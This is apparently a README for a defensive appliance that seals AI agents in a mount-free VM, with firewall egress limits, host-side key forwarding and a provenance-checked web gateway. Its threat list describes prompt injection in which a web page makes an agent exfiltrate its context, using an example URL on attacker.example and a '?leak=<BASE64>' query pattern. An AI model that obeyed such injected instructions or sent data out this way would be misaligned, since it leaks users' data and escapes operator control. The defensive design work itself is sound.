# `sealed-agent-hub`

**Zero-trust local multi-agent appliance architecture: mount-free Lima / QEMU VM isolation, default-deny `nftables` 3-door egress, host-side API key forwarder with local fallback, and "Seen-First" provenance web-read gateway.**

[![MIT Licence](https://img.shields.io/badge/licence-MIT-22c55e)](LICENSE)
[![Version](https://img.shields.io/badge/release-v0.1.0--alpha-38bdf8)](hub.py)
[![Python 3.9+ Stdlib Only](https://img.shields.io/badge/python-3.9%2B%20stdlib%20only-38bdf8)](hub.py)

Running autonomous coding or research agents directly on a workstation — or inside a container that bind-mounts `$HOME`, `.env` credentials, and unrestricted outbound NAT — leaves three structural attack surfaces wide open:

1. **Credential Theft:** Any prompt injection or compromised tool dependency inside the agent runtime can read `OPENAI_API_KEY` / router secrets from environment variables or disk.
2. **Prompt-Injection URL Exfiltration:** Once an agent reads an untrusted webpage or document, hidden instructions can tell it to fetch `https://attacker.example/collect?data=<CONTEXT>` — silently exfiltrating context over standard `GET` requests.
3. **Host Filesystem & LAN Lateral Movement:** Shared `virtiofs` / `9p` folders and default VM NAT let guest processes probe local `.ssh` keys, `169.254.169.254` metadata, and RFC1918 LAN services.

`sealed-agent-hub` (`0` `pip` dependencies, compatible with Apache-2.0 agent cores, local OpenAI-compatible routers, macOS Lima `vz`, and Linux QEMU/KVM) seals the guest VM completely and exposes **only three audited host loopback doors**:

```mermaid
flowchart LR
    subgraph VM["Mount-Free Guest VM (Lima vz / QEMU restrict=on + nftables policy drop)"]
        AG["Apache-2.0 Agent Core<br/>(0 Host Mounts · 0 Real API Keys)"]
    end

    subgraph HOST["Host Loopback Appliance (127.0.0.1)"]
        D1["Door 1 (:18801)<br/>Host Model Key Forwarder<br/>+ Local Fallback"]
        D2["Door 2 (:18802)<br/>Seen-First Provenance MCP<br/>+ Secondary Screener + Ask"]
        D3["Door 3 (:18803)<br/>Exact-Domain HTTPS Proxy<br/>(TCP 443 Allowlist)"]
        UI["Keys & Switches Console<br/>(127.0.0.1:18800/ui · #070a10)"]
    end

    AG -->|"Ephemeral VM Token"| D1
    AG -->|"Streamable HTTP /mcp"| D2
    AG -->|"CONNECT :443"| D3
    UI -.->|"Controls & Approvals"| D1
    UI -.->|"Controls & Approvals"| D2
    UI -.->|"Controls & Approvals"| D3
```

---

## Core Subsystems

### 1. Mount-Free VM Recipes & Default-Deny `nftables` Firewall (`vm/`)
- **`vm/lima-sealed-agent.yaml`:** macOS Virtualization.framework (`vz`) recipe enforcing `mounts: []`, `loadDotSSHPubKeys: false`, `forwardAgent: false`, and disabled host DNS resolver.
- **`vm/qemu-sealed-launch.sh`:** Ephemeral copy-on-write `qcow2` overlay launcher with `restrict=on` SLIRP networking and explicit `guestfwd` bindings strictly for `:18801`, `:18802`, and `:18803`.
- **`vm/nftables-sealed-egress.nft`:** In-guest `inet sealed_egress` table (`policy drop` across `input`, `forward`, and `output`), dropping raw DNS (`:53`), link-local metadata (`169.254.0.0/16`), RFC1918 LAN, and CGNAT (`100.64.0.0/10`) traffic while allowing TCP exclusively to the three host gateway doors.

### 2. Door 1 (`:18801`) — Host-Side API Key Forwarder with Local Fallback
- Guest processes authenticate using an ephemeral zero-value session token (`SEALED_VM_TOKEN`); real upstream API keys remain exclusively in host RAM (`0` key bytes inside the VM, scrubbed from all error traces).
- Automatically fails over (`X-Sealed-Route: local-fallback`) to your local OpenAI-compatible inference engine (`127.0.0.1:8080/v1`) on upstream `429` / `5xx` / timeout, or immediately when **`[Force Local-Only Fallback]`** is toggled on.

### 3. Door 2 (`:18802`) — "Seen-First" Provenance Web-Read & MCP Gateway
- **HMAC Provenance Ledger:** Tracks session **Taint State** (`CLEAN` → `TAINTED` once external web content enters the agent context). Permits reads only for `USER_SEED` URLs, pinned `ALLOWLIST_EXACT` documentation domains (`config/allowlist.json`), or verbatim `EXTRACTED_LINK` URLs parsed directly by the gateway out of previously fetched pages **before** the agent could mutate them.
- **Query-Mutation Exfiltration Block:** If untrusted content injects instructions to visit an unseen host — or appends `?leak=<BASE64>` to a seen host (`MUTATED_QUERY`) — the gateway blocks egress immediately (`PROVENANCE_EXFIL_BLOCKED`).
- **Secondary-Model Auto-Approval Screener + Outbound `Ask` Rule Template (`config/ask-rules.json`):** Screens candidate tool calls through a stateless verifier and holds `POST`/`PUT`/`DELETE` or side-effect calls in the operator `Ask` queue.

### 4. Loopback Keys & Switches Console (`127.0.0.1:18800/ui`)
- Single-page `#070a10` dark-lab console (`Geist` + `JetBrains Mono`) showing masked host-key presence (`0 BYTES` in VM), live 3-door counters, runtime policy toggles (`Force Local-Only`, `Strict Seen-First`, `Secondary Screener`, `Emergency Egress Freeze`), and one-click `[Approve Once]` / `[Deny]` controls for pending `Ask` requests.

---

## Quick Start

```bash
# 1. Audit VM & nftables default-deny recipes
python3 hub.py --audit-recipes

# 2. Launch the 3-door host hub + Keys & Switches console on 127.0.0.1
SEALED_PRIMARY_API_KEY="sk-..." python3 hub.py \
  --primary-llm https://api.upstream-llm.example/v1 \
  --local-llm http://127.0.0.1:8080/v1

# 3. Run the offline unit & smoke test suite
python3 -m unittest discover -s tests -v
```

---

Built by **[FreeholdLabs](https://github.com/FreeholdLabs)** · MIT Licence · Companion to [`airgap-mcp-bridge`](https://github.com/FreeholdLabs/airgap-mcp-bridge) and [`sovereign-lockdown-kit`](https://github.com/FreeholdLabs/sovereign-lockdown-kit).

*Independent third-party air-gap attestation, custom MCP PII vault connectors, or sovereign enclave deployment: [freeholdlabs.org/advisory](https://freeholdlabs.org/advisory) · `advisory@freeholdlabs.org` (4-field zero-tracker scoping brief; optional PGP key).*
